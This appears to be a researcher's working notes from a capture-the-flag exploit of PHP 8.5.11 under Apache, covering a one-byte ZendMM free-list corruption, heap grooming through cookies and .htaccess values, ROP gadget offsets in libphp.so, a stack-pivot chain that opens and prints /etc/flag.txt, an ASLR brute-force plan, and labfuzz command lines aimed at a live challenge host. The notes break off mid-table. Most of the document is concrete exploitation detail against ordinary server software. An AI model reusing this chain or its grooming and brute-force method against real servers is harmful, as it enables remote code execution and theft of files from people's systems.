then the head chunk's 8 words, the same chunk at `+0x30`, the next head and a 32-word window.

Heap struct (lab, one worker): `alloc_globals` -> `0x7ffff7000040`; `+0x10` and `+0x18` both
`0x53858`; the heap cookie at `+0x20` (random per process); `free_slots[7]` at `+0x58` =
`0x7ffff7002578`.

The head chunk:

```
user+0x00  0x00007ffff70025af   plain next head  (this is what gets popped)
user+0x08  0xfffffffe00000008
user+0x10  0x00007ffff4eb4228   a pointer into libphp.so
user+0x18  0
user+0x20  8
user+0x28  0x8000000000000000
user+0x30  obfuscated copy      (decoded below)
user+0x38  0x00007ffff70025e8
```

Decoding `user+0x30` the way `_emalloc_56` does, `(u64)val ^ cookie` then `bswap`, gives
`0x00007ffff70025b0`. The natural chain step for a 56-byte bucket is `+0x38`, and
`0x7ffff7002578 + 0x38 = 0x7ffff70025b0`. So the two words disagree by exactly one byte: the
stored head is one below the aligned chain position.

Consequence: the consumer's `$_COOKIE` allocation pops the aligned chunk, and the *next*
56-byte allocation is handed `0x7ffff70025af`, one byte early. Every 56-byte allocation after
that in the same request is shifted by one, which is how a cookie string ends up overlapping
the fields of the array that PHP is filling - and, one step further, the fields of the
per-request `zend_ini_entry` that `zend_restore_ini_entry_cb` later calls through.

Sweep of the cookie shape, one producer/consumer pair per run, all at `-ckgroom 8`:

| cklen | char | mode | head | next head |
|---|---|---|---|---|
| 20 | B | SIGABRT | 0x7ffff7002578 | 0x7ffff70025af |
| 24 | B | clean | - | - |
| 28 | B | SIGABRT | 0x7ffff7002578 | 0x7ffff70025af |
| 31 | B | clean | - | - |

The pair is identical across lengths, and `-ckhead 4142434445464748` with `-ckchar Z` did not
move it either. So the corrupted pointer comes from the producer's fixed allocation pattern,
not from cookie text; the cookie length only decides whether the shifted chunk is the one the
array allocation takes. Two practical consequences:

1. The heap layout is deterministic run to run, which is what a remote chain needs.
2. To steer the address we must vary the *producer*'s field mix (`-groom`, `-groomlen`,
   `-size`), not the consumer's cookies. The cookies then decide which shifted chunk we read
   back as an INI entry.

Corrections to earlier notes: the crashing frame chain in the current build is
`php_sapi_filter -> php_default_treat_data -> php_auto_globals_create_cookie ->
_zend_new_array_0 -> _emalloc_56`, and the version is confirmed PHP 8.5.11 on both sides
(`X-Powered-By: PHP/8.5.11`, `/usr/src/php-8.5.11/...`, `/libphp.so` 25712880 bytes).
Relevant CVEs: CVE-2026-109619 (GHSA-6wmf-4rv5-p3rp) and CVE-2026-109618
(GHSA-w8hw-w9fx-j79w), both "Avoid state corruption via bailout", fixed in 8.5.12 - these are
the ones we drive. CVE-2026-129474 (GHSA-8mjj-2r7p-4hg2, magic-method backtrace UAF, fixed in
8.5.13) is present in the build but needs userland `__call()`, and `index.php` is static.

## Measured corruption model (local core lab, `setarch -R`, ASLR off)

Two heaps are in play, both ZendMM segments allocated from libc:

| heap | base seen with ASLR off | holds |
| --- | --- | --- |
| request (non-persistent) | `0x7ffff7000000` | cookie strings, the `$_COOKIE` array chunks |
| persistent | `0x5555558…` / `0x5555559…` | `.htaccess` INI names and values, `zend_ini_entry` structs |

`alloc_globals` -> `*(u64*)alloc_globals` = the active heap struct; the cookie array lives at
`heap+0x40+8+56*n` (56-byte bin), the cookie string at `+0x20`, `free_slots[7]` at `+0x58`.

Abort mode (the common one, ~1 run in 3 for the reference config): `zend_mm_panic
("zend_mm_heap corrupted")` from `_emalloc_56.cold` (rip `base+0x1c5274`; occasionally plain
`_emalloc.cold`) <- `_zend_new_array_0` <- `php_sapi_filter` <- `php_default_treat_data` <-
`php_auto_globals_create_cookie` <- `zend_activate_auto_globals` <- `php_hash_environment` <-
`php_request_startup` <- `php_handler`.

Faulting mode (rare, 1 hit in ~30 so far): SIGSEGV at `call *0x8(%rax)` inside
`zend_restore_ini_entry_cb` (libphp `+0x779a6d`) <- `zend_ini_deactivate` <- `zend_deactivate`
<- `php_request_shutdown`, with `rdi = rax = 0x5555558003df` (persistent heap, i.e. the
`zend_ini_entry` itself), `rsi = 0x4020087800`, `rdx = 0x1000`, `rbx = 0x7ffff700b120`,
`rbp = 0x7ffff700b1c0`.

The defect is a **one-byte displacement of the 56-byte free list**. At the abort the head
chunk's plain next-head pointer disagrees with the obfuscated twin
(`(u64)val@user+0x30 ^ cookie`, then `bswap`) by exactly one byte, e.g. head
`0x7ffff70029a0` says next = `0x7ffff70029d7` while the aligned step is `+0x38` = `0x…2a10`
for the following chunk. Every later 56-byte allocation is therefore handed an address one byte
early and the whole window shifts by one byte - that is the primitive.

Chunk content of the corrupted array (56-byte class, user = chunk+8):

```
+0x00 next chunk pointer (plain)      +0x28 uCallFlags 0x8000000000000000
+0x08 uTableSize/uIter 0xfffffffe00000008
+0x10 arData -> libphp .data        +0x30 uKey.obfuscated_key (XOR cookie)
+0x18 uMask 0                        +0x38 next chunk's +0x00
+0x20 nNumOfElements 8
```

## Steering the window (producer sweep, reference config `-ckgroom 8 -ckchar B -cklen 24`)

| producer | result | head -> next |
| --- | --- | --- |
| mix, 300 MB | SIGABRT | `0x…25e8` -> `0x…261f` |
| mix + 64 or 500 groom fields x 63 B | clean / same | `0x…25e8` -> `0x…261f` |
| mix + 8 groom fields x 24 B (56-byte class) | SIGABRT | `0x…2968` -> `0x…299f` (slid 10 chunks) |
| mix 320 MB / urlenc 1.016 GB | clean | - |

So 56-byte-class allocations (groomlen 20..31) slide the corrupted window, 63-byte fields
(64-byte bin) do not, and `-ckhead` did not move the pointer at all. The layout is otherwise
deterministic run to run, which is what makes the fixed-ASLR lab reproducible and a remote base
brute force worth considering.

## Labelled INI probe (`.htaccess` with 26 `php_value` entries)

`tmp/lab/htdocs/.htaccess` now carries 7 plain directives plus 26 `php_value` lines, each value
24 chars = one letter x 8 + the ruler `0123456789ABCDEF` (`session.name` A.., `session.save_path`
B.., .. `html_errors` Z..). Grepping a core for the ruler locates a labelled INI value, and mapping
the core file offset through the ELF program headers puts it at `0x55555590e778` - the
**persistent** heap, the same heap the faulting INI entry lives in. 213 ruler copies exist in one
core, so these strings are the controllable refill source for the persistent heap, while the
request heap at `0x7ffff700…` is refilled by the groomed cookie fields. That is why the two heaps
have to be steered with two different knobs.

## ROP material in `libphp.so` (own `bin/gadgethunt`, PIE, no stack canary issues)
`pop rdi; ret` 1857 (first `0x19ce02`), `pop rsi; ret` 1399 (`0x18b8f6`), `pop rdx; ret` 45
(`0x1942ce`), `pop rax; ret` 80, `pop rcx; ret` 19, `leave; ret` 16 (`0x20b614`),
`mov rdi,rax; ret` 27, `syscall` 20 (`0x17d125`, `0x274f7a`), `ret` 27436.

Pivots: `mov rsp,rbx` 6 sites (`0x2380a9`), `mov rsp,rbp` 5 (`0x555f81`), and **`mov rsp,rdi`
one site, `0x6398e2`**, which is the tail of `zend_switch_api`. It is a full stack switch plus
callee-saved restore plus indirect jump - one controlled chunk gives rsp, rbp, rbx, r12-r15 and
the jump target in one shot:

```
mov %rdi,%rsp ; mov 0x40(%rsp),%r8 ; ldmxcsr (%rsp) ; fldcw 0x4(%rsp) ;
mov 0x10(%rsp),%r12 ; 0x18 %r13 ; 0x20 %r14 ; 0x28 %r15 ; 0x30 %rbx ; 0x38 %rbp ;
lea 0x48(%rsp),%rsp ; mov %rsi,%rdx ; mov %rax,%rdi ; jmp *%r8
```

PLT stubs usable for the read-and-echo chain: `open 0x18abe0`, `read 0x18fdf0`,
`write 0x1880d0`, `lseek 0x192ca0`, `close 0x193650`, `php_output_write 0x185ba0`,
`php_printf 0x185bd0`, `ap_rwrite 0x189c80`, `memcpy`, `_estrdup`, `strcmp`.

Planned chain once a controlled `rdi`/`rax` is proven: pivot at `0x6398e2` with the fake frame
pointing back into our chunk, then `pop rdi` -> `/etc/flag.txt`, `pop rsi` -> `open`,
`mov rdi,rax; ret` -> `pop rsi` buf, `pop rdx` len, `read`, and finally
`php_output_write(buf, len)` so the flag lands in the HTTP response body.

## What the faulting call actually gives us (verified against the disassembly)

`zend_restore_ini_entry_cb+0x8d` (libphp `+0x779a6d`) is:

```
mov 0x10(%rax),%rdx ; mov %rax,%rdi ; mov 0x30(%rax),%rsi ; mov 0x20(%rax),%r8 ;
call *0x8(%rax)
```

so one 56-byte region supplies rip (`+0x08`), rdi (the region itself), rdx (`+0x10`),
r8 (`+0x20`) and rsi (`+0x30`). The `mov rsp,rdi` gadget at `+0x6398e2` then sets
`rsp = rdi` = that same region, loads r12-r15/rbx/rbp from `rsp+0x10..0x38`, sets
`r8 = rsp+0x40`, does `rsp += 0x48` and `jmp *%r8` - so pointing r8 at any `ret` gadget starts
a chain written into the region itself, and rdi/rax are left pointing at the region, which is
usable as the filename and buffer arguments without ever knowing its absolute address.

`php_printf` is at `+0x63bca0` (PLT `0x185bd0`), `php_output_write` at `+0x642bf0`
(PLT `0x185ba0`); `php_printf(buf)` only needs rdi, which the pivot already gives us.

## Crash-mode parity

With the reference config and `-cmode progress`, the local worker alternates deterministically:
odd reps SIGABRT (free-list panic), even reps serve cleanly. Re-use that instead of random
retrying: pick the parity you want by choosing the rep number.

### Verified allocator state, from `tmp/lab/core5-tag1.crash`

ASLR off (`setarch -R`), request heap at `0x7ffff7000000` (2 MiB),
`alloc_globals` = the heap struct at that address. Its `cookie` (word at
`heap+0x60`) was `0x19ef55c83dc5ebca`; the free-slot heads are the words from
`heap+0x70` up, one per size class. Only **one** class was displaced:

| heap offset | head chunk | head's user+0 (`next`) | state |
|---|---|---|---|
| `+0x98` (class 56) | `0x7ffff70029a0` | `0x7ffff70029d7` | **odd** - displaced by `0xf7` |
| all other slots | `0x7ffff700e000`, `…011070`, `…017080`, `…0190c0`, `…00d100` | aligned | clean |

XOR of the stored word with the cookie gives the *effective* pointer
`0x00007ffff70029d8`, which is 8-aligned: the misalignment comes from the `next`
word being written from our byte and then re-read, so `next = base + our_byte`.
The head's own words matched a `HashTable` written by `_zend_new_array_0`
(`+0x20 nNumOfElements = 8`, `+0x10 arData = 0x7ffff4eb4228` in libphp
`.data`). The neighbouring clean slots' chunks hold cookie string bytes
(`user+0x30` read as ASCII gave `sion.cg_`, `ession.s`, `sion.con`, `xire " s`,
`XX012345`), i.e. the small-object run around the array run is made of our
cookie keys and values.

Consequence for the two candidate RCE routes:

1. **The INI route** (mode B, `zend_restore_ini_entry_cb`): one 56-byte region
   supplies `rip`, `rdi`, `rsi`, `rdx` and `r8` with no pointer-chasing, so a
   single region becomes a `call` into a chain written at `region+0x40`.
   Needs about 1 hit per 24 reps, so a background hunt is the cheapest way.
2. **The free-list route** (mode A): the corrupted class-56 chunk is a
   `HashTable`, so only `nNumOfElements`/`nTableMask` (through the pair count)
   and the `uTableSize`/`uInit` halfwords are ours today. `-ckmid` writes at
   value offset 8 and is the test that decides whether the `next` word itself
   can be filled from the cookie.

Both routes still need the `/libphp.so` base, so the first chain stage must be
self-relative (`rdi`/`rax` already point at our region) and a heap-content leak
into the response body is the next thing to look for.

## One-guess ASLR plan for the INI route

The remote has ASLR on, so the address in `call *0x8(%rax)` cannot be hard-coded.
It does not have to be guessed from scratch, because the entry is a live INI entry
whose `on_modify` already points into `/libphp.so`: the high bytes are a valid
`0x7fff…` mapping address and only the low bytes are ours to write. Apache prefork
forks each new worker from the parent, so **the library base does not change when
the worker restarts** - it is fixed for the life of the instance.

That reduces the problem to the bits of the base we cannot write. A library is
page-aligned, so bits 0-11 are zero and only bits 12-23 have to be matched when we
supply three bytes:

$$\text{candidates} = 2^{12} = 4096,\qquad
\text{cost} \approx 4096 \times 50\,\text{ms} \approx 3.5\ \text{min per instance}$$

The sequence against one instance is therefore:

```mermaid
sequenceDiagram
    participant C as labfuzz
    participant A as Apache worker
    C->>A: Cookie header (fillers + rulers + INI value)
    A-->>C: crash, worker restarts, base unchanged
    loop up to 4096 candidate mid-bits
        C->>A: same header, on_modify = base|candidate<<12 | pivot_off
        A-->>C: 200 OK when the guess was right
    end
    Note over A: pivot gadget: mov rsp,rdi ; jmp *0x40(%rsp)
    A->>A: chain runs from the region: open, read, php_printf
    A-->>C: response body holds /etc/flag.txt
```

Why one guess is enough: the pivot (`mov %rdi,%rsp` … `jmp *%r8`) sets the stack
pointer to the region itself and takes the next target from region+0x40, so the
whole ROP chain lives in the same 56 bytes and every address in it is
`base + known_offset`, which is correct under the *same* guessed bits. The chain is
`open("/etc/flag.txt")` → `read(fd, region+0x200, 64)` → `php_printf`, so the flag
comes back in the HTTP body.

What is still open: which offset inside the 24-byte INI value becomes `on_modify`.
`-ckmid` writes at value offset 8 for that reason, and the hunt result decides
whether the value byte string has to be shifted.


`bin/labfuzz` (`challenges/Den_gode_gamle_web_server/solver/labfuzz`) gained `-ckbytes <hex>` (tag every cookie filler the same way)
and `-ckphase/-ckphasechar` (one extra cookie pair to move the filler stream's 56-byte phase).
`tmp/lab/phaseread.py <gdblog> <core>` prints the corrupted head from the gdb log, the address of
our tagged filler stream from the core, and `(head - stream) mod 56` - that last number is what
has to reach 0 for a tagged cookie value to sit exactly on the corrupted chunk.
`tmp/lab/mkht.py <len> <count>` and `tmp/lab/mkht2.py <spec.json>` write the labelled
`.htaccess`; `tmp/lab/entrymap.py <core> <rdi>` decodes an INI entry address into which
directive and byte offset covers each field the faulting call reads.

## Per-lane document roots (harness fix)

Lanes used to share `tmp/lab/htdocs/.htaccess`, so parallel reps clobbered each other's
INI shape. `tmp/lab/one5.sh` now honours `DOC` (default `tmp/lab/htdocs`) and rewrites
the `DocumentRoot` line of the generated `gdb.conf.$PORT`; `tmp/lab/mkht.py` honours the
same `DOC` env. A lane is therefore fully described by `PORT` + `DOC` + its labfuzz args:

```
DOC=$PWD/tmp/lab/htdocs.8138 python3 tmp/lab/mkht.py 24 26
PORT=8138 DOC=$PWD/tmp/lab/htdocs.8138 ARGS="-host 127.0.0.1:8138 -ckgroom 8 ..." \
  sh tmp/lab/one5.sh s1r1
```

Per-port docroots `htdocs.8138`, `htdocs.8141`, `htdocs.8144` exist (each holds a copy of
`index.php`). The three-shape hunt (24/26, 28/20, 40/14) writes `core5-s1.crash`,
`core5-s2.crash`, `core5-s3.crash` on the first SIGSEGV rep of that lane.

## chainbuild chunk model (rewritten)

`bin/chainbuild` lays the chain with one function, `putAbs(vals, entryN, word)`: the
`zend_ini_entry` sits at `chunkStart + textOff` inside value 0's 56-byte chunk, so a word
aimed at `entry+N` lands in chunk `(textOff+N)/56` at offset `(textOff+N)%56`, and only
offsets in `[textOff, textOff+24)` are our value text. Consequence worth remembering: the
stack pointer after the pivot is `entry+0x48` and pops advance by 8, so with `textOff 32`
only 3 of every 7 popped words are ours - the other 4 read the allocator header words of
the following string chunk (`0`, hash, `len`). `-text-off` is the knob that shifts that
phase once a real mode-B core says where the entry starts.

* `-stage leak` writes `%s%d%s` as value 0 (plain text in `spec.json`, not hex) and
  `php_printf` at `entry+0x08`.
* `-stage chain` writes the pivot at `entry+0x08`, a `ret` at `entry+0x40` (the pivot ends
  in `jmp *%r8` with `r8 = [entry+0x40]`, so that `ret` pops `entry+0x48` and starts the
  chain), then `open` -> `read` -> `write` words from `entry+0x48`.

## Per-port docroots need the `<Directory>` line too

`tmp/lab/gdb.conf` only allows `.htaccess` overrides inside one `<Directory>` block:

```
<Directory "./tmp/lab/htdocs">
    AllowOverride All
```

Pointing `DocumentRoot` at `htdocs.$PORT` without rewriting that line makes Apache ignore
every `php_value` line (`php_value not allowed here` in `error2_log.$PORT`), which silently
changes the crash mix: 75 reps came back "clean" that way. `one5.sh` now seds both lines, and
a lane is started as

```
DOC=$PWD/tmp/lab/htdocs.$PORT python3 tmp/lab/mkht.py <len> <count>
PORT=$PORT DOC=$PWD/tmp/lab/htdocs.$PORT ARGS="-host 127.0.0.1:$PORT ..." sh tmp/lab/one5.sh <tag>
```

## Reproduction status, 2026-12-01 late

Ten lanes (reference producer config, INI shapes 24x26, 28x20, 40x14, 56x10, 24x40, plus
`-repeat 3`, `-pairs 2 -consumers 5`, and `-cmode progress` / `-mode urlenc` /
`-mode fields -cmode multipart` variants) reproduce the common mode-A abort and the clean
rep alternation, but no mode-B `SIGSEGV` in ~200 reps. Six consecutive probes against the
live instance each died with `write: broken pipe` mid-body, i.e. the remote crashes exactly
like the lab, so the difference is which bin the corrupted chunk is handed back from.

## Chain transport

`bin/labfuzz -ckseq <hex>` slices one byte string across consecutive filler cookie values
(`cklen` each), and `bin/chainbuild -out-hex <file>` writes the chain in exactly that form,
so one `Cookie` header carries pivot + `open`/`read`/`write`. Live attempt is one command:

```
bin/labfuzz -host <instance>:1337 -tls -chunked -mode mix -cmode progress \
  -ckgroom 8 -ckchar B -cklen 24 -groom 8 -groomlen 24 -groomchar C \
  -ckseq "$(cat tmp/lab/ckseq.txt)"
```

`tmp/lab/onhit.sh <tag>` dumps the faulting call, registers and `entrymap.py` decode for one
lane rep, e.g. `sh tmp/lab/onhit.sh q1r7`.

## Mode-B hunt, twelve lanes (2026-12-02 00:25 CET)

Twelve gdb-traced lanes run in parallel, each on its own `PORT` with its own `DOC`,
`gdb.conf.$PORT`, `gdbcmd5.$TAG`, `gdb5-$TAG.log`, `one4-$TAG.out` and `core5-$TAG.crash`:

| lanes | ports | what differs |
|---|---|---|
| `q1`..`q5` | 8138, 8141, 8144, 8147, 8150 | `.htaccess` shape 24x26, 28x20, 40x14, 56x10, 24x40; producer `-ckgroom 8 -ckchar B -cklen 24 -groom 8 -groomlen 24 -groomchar C` |
| `24`,`28` | 8153, 8156 | same `.htaccess` 24x26/28x26, producer `-repeat 3` and `-pairs 2 -consumers 5` |
| `n1`,`n2`,`n3` | 8159, 8162, 8165 | producer/consumer modes `-cmode progress`, `-mode urlenc -cmode progress`, `-mode fields -cmode multipart` |
| `o1`,`o2` | 8168, 8171 | the plain probe `-ckgroom 8 -ckchar B -cklen 24`, which is the config that recorded the only `SIGSEGV` at `zend_restore_ini_entry_cb` |

Two harness details that matter when launching a lane:

- `ARGS` is the whole `labfuzz` command line (`one5.sh` line 78 uses `${ARGS:-}` verbatim),
  so it must include `-host 127.0.0.1:$PORT`. A lane without it silently probes the plain
  server on 8137 instead of its own Apache.
- A `spec` string split with `set -- $spec` puts the first flag of `ARGS` into the tag field.
  Use `|` as the separator and `${spec%%|*}` / `${rest%%|*}` / `${rest#*|}` instead.

After about 700 reps across the ten `q`/`2`/`n` lanes the crash mix is still the alternating
`zend_mm_panic` abort and clean rep, with no `SIGSEGV` at `zend_restore_ini_entry_cb+0x8d`.
The `o` lanes on the plain probe are the shortest path to a mode-B core, because that probe is
the only configuration that has produced one.

### What varies, and what has not produced mode B yet

Every lane, whatever its flags, alternates `zend_mm_panic` (odd reps) and clean (even reps).
That regularity means one rep only walks a couple of request cycles, so the sweep has to change
what the heap looks like at the moment the corrupted 56-byte chunk is handed out. Lanes now
cover these axes, 45 to 100 reps each, all still mode A:

- cookie value length `-cklen`: 20, 22, 24, 26, 28, 30, 64, 176 (tags `b20`..`b176`)
- cookie groom count `-ckgroom`: 0, 4, 8, 12, 16 and groom length `-groomlen`: 16, 24, 32, 40,
  with `-groomchar` A and C (tags `g0`..`gC0`)
- producer rounds `-repeat`: 1, 2, 3, 5, 8, 10, 20 and `-pairs`/`-consumers` up to 5 and 16
  (tags `p1`..`p4`, `r5`, `r10`, `r20`, `c8`, `c16`, `p5x4`, `cons3r2`, `mixr8`)
- the persistent side, which is where mode B's `zend_ini_entry` lives: `.htaccess` value count
  and length, 26 values at lengths 16/24/32/40/56, plus 10, 34 and 60 values (tags `v24-26`,
  `v32-26`, `v40-26`, `v16-26`, `v56-26`, `v24-60`, `v24-10`, `v48-34` on ports 8200..8221)

Two gotchas when reading a watcher's report. `core5-vis1.crash` is an old core from a retired
lane, so a bare `core5-v*` glob false-matches it; list the explicit tag names. And the mode-A
abort of a `-cklen 176` rep can happen before gdb has a stack, leaving `No stack` in the log at
the `bt` line; the `==REGS==` block printed just before it still has the registers.

## The victim record, read out of `core5-tag1.crash` (2026-12-02 00:57 CET)

`gdb -batch -ex "x/64gx 0x555555800300" $PFX/bin/httpd core5-tag1.crash` shows the region mode B
faults in. It is glibc heap (the httpd `brk`, `0x555555800000` with ASLR off), not a ZendMM
segment, and it holds `0x60`-stride ini-entry records:

| address | words |
|---|---|
| `0x555555800310` | `0x40237918`, `0x7ffff417b2b0`, `0x18`, `0x7ffff51497e0` |
| `0x555555800370` | `0x1d600000001`, hash, len `0x16`, then the text `default_socket_timeout` |
| `0x5555558003e0` | `0x40237970`, `0x7ffff3f9e1a0`, `0x10`, `0x7ffff51497e0`, `-`, `0x40200878` |
| `0x5555558004b0`..`0x5f0` | four records at stride `0x60` whose key strings are `SEEK_SET`,
  `SEEK_CUR`, `SEEK_END`, `LOCK_SH` |

So each record carries a real libphp function pointer at `+0x08` (`0x7ffff3f9e1a0`,
`0x7ffff417b2b0`) - exactly the slot `zend_restore_ini_entry_cb+0x8d` calls through.

**Displacement model, which this dump pins down.** ZendMM 8.5 stores the free-list `next` XOR-ed
with the heap cookie, so overwriting one byte of that word hands out `real & ~0xff | (our_byte ^
cookie_low_byte)`. The recorded mode-B `rdi = 0x5555558003df` is `0x5555558003dc` with a low byte
of `0xdf`. Two consequences, both measured rather than assumed:

- `-ckbytes` does not pin the entry position. `mm->cookie` is drawn when the heap is created, so
  every rep (each rep restarts httpd under gdb) has a different cookie and therefore samples a
  different low byte. A lane with a fixed byte still walks the whole 256-byte window across reps;
  the byte only shifts which window slot each rep lands on.
- On a live instance the opposite holds: prefork forks workers from the parent, so the cookie and
  the libphp base are both fixed for the life of an instance. One instance gives one entry
  position, and a fresh instance gives another. So the live hunt is over instances as well as
  bases.

Lanes `y10`..`y60` (byte values `0x10..0x60`) and `x00`..`x0a` (`-ckbytes 45 44 47 46 41 43 49 4b`)
each sample that window from a different offset; lanes `m1`..`m8` (ports 8174..8195) vary the
Cookie parameter name with `-ckname k|kk|key|session|x|yyyy|nc3|aaa`, which moves where the value
chunks sit, and are the newest axis.

**Leak stage without knowing the heap base.** The dispatcher and the two `zend_string *` fields
are all ours if the entry lands inside the persistent copy of our Cookie header, but then their
absolute values need the heap base as well as the libphp base. Choosing `fmt` in libphp's rodata
avoids that: `php_printf(fmt, entry+0x10, entry+0x30)` with `fmt = libphp + offset_of"%p"` prints
the value of any address we name, so one libphp guess leaks a heap pointer from a known global,
and the second round can use it. Candidate global: the one that holds `0x7ffff7000040` in the lab
(the `alloc_globals` we already walk from), which gives the heap and the class-56 free-list head.

## What one byte actually chooses for `rip` (2026-12-02 01:15 CET)

The mode-B fault is `call *0x8(%rax)` in `zend_restore_ini_entry_cb+0x8d`, i.e.
`entry->on_modify(entry, ...)`. The corrupted word is the free-list `next` of the chunk that
becomes the entry, and ZendMM stores it XOR the heap cookie, so our byte replaces only the
**low byte of the stored `on_modify` pointer**:

    rip = (on_modify & ~0xff) | (our_byte ^ cookie_low_byte)

So one declared directive gives 256 reachable `rip` values: the 256-byte block that its
`on_modify` starts in. The lever is therefore **which directives we put in `.htaccess`** - each
name selects a handler, and a handler selects a block. Two blocks matter to us:

| block | contents we can use |
|---|---|
| `+0x639800` | `make_fcontext` `+0x639860`, `trampoline` `+0x639890`, `finish` `+0x639897`, `jump_fcontext` `+0x6398b0` - and the only `mov %rdi,%rsp` in the library at `+0x6398e2`, inside `jump_fcontext` |
| `+0x63bc00` | `php_printf` at `+0x63bca0` |

`nm` says no `On*`/`OnChange` handler starts in either block, so neither the pivot nor
`php_printf` is reachable as `rip` directly; the reachable set is the handler's own 256 bytes.
Handler density by block (`nm | grep OnUpdate|OnModify`, top): `+0x1ab` 13, `+0x544` 12,
`+0x77b` 8, `+0x63c` 8, `+0x3ef` 6, `+0x3f1` 5, `+0x19f` 5, `+0x7b9` 4, `+0x5f3` 4, `+0x58a` 4,
`+0x1ec` 4, `+0x1b2` 4, `+0x19d` 4. Naming the handler behind a mode-B hit is the next unknown
that decides the chain, and one core answers it.

Fixed addresses for the leak stage, from `nm`/`readelf`/`strings` on `work/libphp.so`
(`.rodata` vaddr == file offset `0x801000`, size `0xcc5014`, so a `strings -t x` offset is
already a libphp offset):

| thing | libphp offset |
|---|---|
| `alloc_globals` (`.bss`, first word was `0x7ffff7000040` in the lab) | `+0x175bd08` |
| `executor_globals` | `+0x175c040` |
| `compiler_globals` | `+0x175c800` |
| `"%u"` | `+0x102b1f0` |
| `"%p"` | `+0x1319a3f` |

No usable `/etc/...` path string exists in the library, so the flag filename has to come from
our own Cookie text in the heap - which is why `-heap` had to become a chainbuild parameter.

## Sweep tally and the harness changes that came out of it (01:20 CET)

3952 `gdb5-*.log` rep logs and 1835 `one4-*.out` results exist. Every one of them is either the
mode-A `zend_mm_panic` abort or clean: **zero SIGSEGV** in the current runner generation, and
`core4-ck1`, `core4-lbl2`, `core4-ru1` are all SIGABRT too. Grep the cores for a signal only
through the gdb log, not the core file itself: every core maps libphp's rodata, so a bare
`grep restore_ini_entry core5-*` matches all of them.

New lanes `s28`, `s40`, `s56`, `smix` (ports 8248, 8251, 8254, 8257) run the same shape but with
the **chainbuild spec** as `.htaccess`, so their `php_value` values hold our own pointer words:
if one of these segfaults, the decoded entry is already carrying a live libphp pointer.

Tool changes:
- `challenges/Den_gode_gamle_web_server/solver/chainbuild`/main.go` gained `-heap` (address of value 0's chunk start), `-path-value` and
  `-buf-value`. Value `i`'s 24 text bytes sit at `heap + 32 + 56*i`, so the flag path and the
  `read()` buffer are addressed from the heap base alone while the gadgets are addressed from the
  libphp base: two independent sweeps instead of one 24-bit guess. `putBytes` writes a string at
  an entry-relative offset inside one value. Verified dry runs:
  `bin/chainbuild -stage leak -out tmp/lab/spec-leak.json -out-hex tmp/lab/ckseq-leak.txt` and
  `bin/chainbuild -stage chain -heap 0x555555800000 -base 0x7ffff3a00000 -count 30
  -out tmp/lab/spec-chain.json`.
- `tmp/lab/mkht2.py` now honours `DOC` (it used to hard-code `tmp/lab/htdocs`) and imports `os`.
- Instance note: CTFd reported the fresh instance `"status":"running"` with `expires_at`
  `2026-12-02T02:00:02Z`, the TLS handshake completed, and plain HTTP answered `404` from the Go
  front proxy, yet HTTPS requests returned no status (`code=000` in ~90 ms) for over seven
  minutes. The backend was still cold while the proxy was already up.

## What the 5535 rep logs actually say about the crash modes (02:45 CET)

`cat gdb5-*.log | grep -oE 'received signal SIG[A-Z]+'` over all 5535 logs gives **1823 stops, all
SIGABRT**, and the frame histogram below. So the free-list corruption surfaces as `zend_mm_panic`
from the allocation that pops the corrupted chunk; the pop site is almost always the same one:

```
1823  #3 zend_mm_panic
1756  #5 _zend_new_array_0     #4 _emalloc_56.cold   (1685 of them under #6 php_sapi_filter)
  70  #6 rfc1867_post_handler  (multipart consumer)
  68  #6 php_default_treat_data (the cookie hash table itself)
  67  #4 _emalloc.cold         #5 _estrndup          (cookie name/value duplication)
```

Mode B is not in this generation at all. The only surviving mode-B evidence is `tmp/lab/gdb-bt.log`
(21:15, its core is gone): SIGSEGV at `zend_restore_ini_entry_cb+0x8d` under `zend_ini_deactivate`
→ `php_request_shutdown` → `php_handler`. That log was a `bt`-only batch, so the entry word was
never dumped, and the open question - whether `0x8(%rax)` is one of our Cookie words or a real
`on_modify` pointer whose low byte we flip - is still open. It needs one SIGSEGV core.

## Fresh worker versus warm worker (02:50 CET)

`tmp/lab/fast.sh` starts a plain Apache per rep with `ulimit -c unlimited`, so the kernel writes
the core and a rep costs about two seconds; `readelf -n` reads the signal from the ELF note. With a
**fresh** server every rep, none of these shapes produced a single core:

| shape | `php_value` count | `-cklen` | reps | cores |
|---|---|---|---|---|
| `htdocs` | 26 | 24, 32, 40, 1024, 4096 | 25-60 each | 0 |
| `htdocs.six` | 6 | 24, 28 | 25-40 each | 0 |
| `htdocs.spec` | chainbuild spec | 20, 28 | 60 each | 0 |
| `htdocs` live shape | 26 | 24 (`-chunked -mode mix -cmode progress -size 1048576`) | 40 | 0 |

With a **warm** single worker (`tmp/lab/serve.sh`) the same shapes abort on every rep
(`RESULT tag=s1-htdocs-24 reps=100 clean=0 abort=100 segv=0`). So the pop is a property of the
request *sequence* - one request frees the entry, the next one pops it - and not of the value
lengths, which is where the earlier sweeps were spending their time. Value length still decides
what the popped chunk is filled with, which is what mode B needs.

The live instance behaves better than the lab: with `-size 1048576` the producer's connection dies
mid-write (broken pipe = the worker crashed) while all three consumers still return
`200 3431` - the counter page - so every candidate yields a readable body to inspect.

## Harness fixes that this session paid for (02:50 CET)

- `labfuzz -dump` takes a directory argument (`dumpDir = flag.String("dump", ...)`, line 56) and
  writes each body as `NNN-status-len.html`. A bare trailing `-dump` makes Go's flag package print
  usage and send **no request at all**, which is why the earlier 17920-candidate live sweep
  reported 17920 misses without exercising PHP once.
- `challenges/Den_gode_gamle_web_server/solver/labfuzz`/main.go` now owns the connection in a `link` type whose `send` re-dials and retries
  once. A worker that dies mid-request used to take every later request in that candidate with it.
- `tmp/live1.sh` passes `-heap`, gives each lane its own `-dump` directory and its own
  `live-spec.$$.json`/`live-ckseq.$$.txt` (five lanes shared one file before), clears the dump
  directory per candidate, and greps the **dumped body** for the marker or a long hex pointer.
  Detection cannot use stdout: stdout only carries statuses and body-length digests.
- `tmp/lab/fast.sh` appends each rep's `labfuzz` line to `fast-<tag>.out`; before this the per-rep
  detail was thrown away with the lane's stdout.
- Live sweep rate with `-size 1048576`: about **0.6 s per candidate**, so five lanes cover the
  17920-candidate base window (`0x7ffff3a00000 + i*0x1000`, i = 0..17919) in roughly 36 minutes.

## What actually moves the live instance (twelve-shape probe, 2026-12-02 01:57)

`sh tmp/probe2.sh` sends twelve request shapes, eight reps each, and histograms the
`prod`/`c0..cN` status and length pairs. Result on
`den-gode-gamle-web-server-8c26bda6ba880cb3-ctf.challs.challenges-nc3ctf.dk:1337`:

| shape differs by | producer | consumers |
|---|---|---|
